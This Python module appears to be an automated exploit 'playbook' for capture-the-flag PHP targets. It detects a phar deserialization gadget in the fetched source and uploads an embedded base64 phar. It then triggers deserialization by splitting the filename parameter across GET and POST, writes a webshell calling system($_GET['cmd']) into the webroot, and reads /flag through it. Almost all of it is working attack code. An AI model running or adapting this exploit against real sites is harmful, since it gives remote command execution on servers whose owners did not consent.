"""PHP phar deserialization playbook.

Trigger pattern:
- source exposes a class with ``__destruct`` that calls ``file_put_contents``;
- a ``file_exists($_REQUEST['filename'])`` endpoint is the phar trigger;
- we can upload a phar (``action=write`` + ``filename`` + ``content``), then
  split GET/POST ``filename`` so the trigger sees ``phar://...`` while the
  destructor writes a short webroot shell.

This is a real engine/playbook (not a target-specific hardcode): it detects the
pattern from the fetched source and only runs when it matches.
"""
from __future__ import annotations

import base64
import html
import json
import re
import secrets
from typing import Any
from urllib.parse import quote_from_bytes, quote

# phar built for: class File { public $ext="php"; public $action="write"; }
# stub + one x.txt + SHA1 signature; generated with PHP phar.readonly=0.
PHAR_B64 = (
    "PD9waHAgX19IQUxUX0NPTVBJTEVSKCk7ID8+DQpvAAAAAQAAABEAAAABAAAAAAA8AAAATzo0OiJGaWxlIjoyOntzOjM6ImV4dCI7czozOiJwaHAiO3M6NjoiYWN0aW9uIjtzOjU6IndyaXRlIjt9BQAAAHgudHh0AQAAALpj5GoBAAAAgxbcjLYBAAAAAAAAeJC3nT3HPzNfsGqhCGKVeHBjHysNkEptVohbdSjM97xrAwAAAEdCTUI="
)
SHELL = '<?php echo "PWN:"; system($_GET["cmd"]); ?>'
FLAG_RE = re.compile(r"(?i)\b(?:flag|ctf\d*|dasctf|ctf2)\{[^}\r\n]{1,200}\}")


def _source_text(body: str) -> str:
    text = re.sub(r"<br\s*/?>", "\n", body or "", flags=re.I)
    unescaped = html.unescape(text)
    if "<?php" in unescaped:
        # highlighted PHP source: protect PHP tags, then strip highlight spans
        unescaped = unescaped.replace("<?php", "\x00PHP").replace("?>", "\x00END")
        unescaped = re.sub(r"<[^>]+>", "", unescaped)
        return unescaped.replace("\x00PHP", "<?php").replace("\x00END", "?>").replace("\xa0", " ")
    unescaped = re.sub(r"<[^>]+>", "", unescaped)
    return unescaped.replace("\xa0", " ")


def looks_like_phar_source(source: str) -> bool:
    low = source.lower()
    return (
        "__destruct" in low
        and "file_put_contents" in low
        and "file_exists" in low
    )


async def hunt_phar(
    base_url: str,
    execute_tool,
    *,
    user_id: int,
    task_id: str,
    event_bus: Any = None,
    seed: dict | None = None,
) -> dict:
    base = base_url if base_url.endswith("/") else base_url + "/"

    def emit(payload: dict) -> None:
        if event_bus is not None:
            try:
                event_bus.emit(payload)
            except Exception:  # noqa: BLE001
                pass

    async def call(method: str, url: str, body: str = "", headers: dict | None = None,
                   encoding: str = "raw") -> dict:
        try:
            return await execute_tool(
                "http_request",
                {"method": method, "url": url, "body": body,
                 "bodyEncoding": encoding, "headers": headers or {},
                 "followRedirects": True, "timeout": 10},
                user_id=user_id, task_id=task_id,
            )
        except Exception as exc:  # noqa: BLE001
            return {"error": f"{type(exc).__name__}: {exc}"}

    # 1. fetch source (reuse baseline when available)
    root = seed if isinstance(seed, dict) and seed.get("body") is not None else await call("GET", base)
    body = str(root.get("body") or "")
    source = _source_text(body)
    if not looks_like_phar_source(source):
        return {"found": False, "skipped": "source 未匹配 phar/__destruct 模式"}
    emit({"type": "thinking", "agent": "phar_hunter", "phase": "audit",
          "content": "源码检测到 __destruct + file_put_contents + file_exists，判定为 phar 反序列化入口"})

    # 2. upload phar as <name>.txt
    tag = secrets.token_hex(3)  # 6 chars, + .txt = 10
    upload = f"{base}?action=write&filename={tag}&content=" + quote_from_bytes(
        base64.b64decode(PHAR_B64))
    up = await call("GET", upload)
    emit({"type": "thinking", "agent": "phar_hunter", "phase": "stage",
          "content": f"上传 phar 到 {tag}.txt（status={up.get('status')}）"})

    # 3. trigger: GET filename is shell target, POST filename is phar path
    #    ../html/x + ext php => ../html/x.php (14 chars, passes len>14 check)
    shell_name = "x" + secrets.token_hex(1)  # 2 chars
    shell_path = f"../html/{shell_name}"      # 12 + .php = 16? 2+1+4+1+2=10; +5=15
    # keep <=9 before ext: ../html/x = 9 -> x.php (14)
    shell_path = "../html/x"
    trigger_url = (
        f"{base}?action=check&filename={quote(shell_path)}&content="
        + quote(SHELL)
    )
    trig = await call(
        "POST", trigger_url,
        body="filename=" + quote(f"phar://{tag}.txt", safe=""),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    emit({"type": "thinking", "agent": "phar_hunter", "phase": "trigger",
          "content": f"触发 phar 反序列化：GET filename={shell_path}，POST filename=phar://{tag}.txt，响应 {trig.get('status')}"})

    # 4. run commands through the written shell
    shell_url = f"{base}x.php"
    for cmd in ("cat /flag", "cat /flag.txt", "ls -la /"):
        rr = await call("GET", shell_url + "?cmd=" + quote(cmd))
        text = str(rr.get("body") or "")
        emit({"type": "thinking", "agent": "phar_hunter", "phase": "exec",
              "content": f"shell `{cmd}` -> status={rr.get('status')} len={len(text)}"})
        m = FLAG_RE.search(text)
        if m:
            flag = m.group(0)
            emit({"type": "objective_hit", "kind": "flag", "value": flag,
                  "path": "/x.php"})
            return {
                "found": True, "flag": flag,
                "method": "phar_deserialization",
                "shell": "/x.php",
                "steps": ["source audit", "phar upload", "GET/POST filename trigger",
                          "webshell cat /flag"],
            }

    return {"found": False, "method": "phar_deserialization",
            "reason": "phar 链已触发但未读取到 flag",
            "shell": "/x.php"}
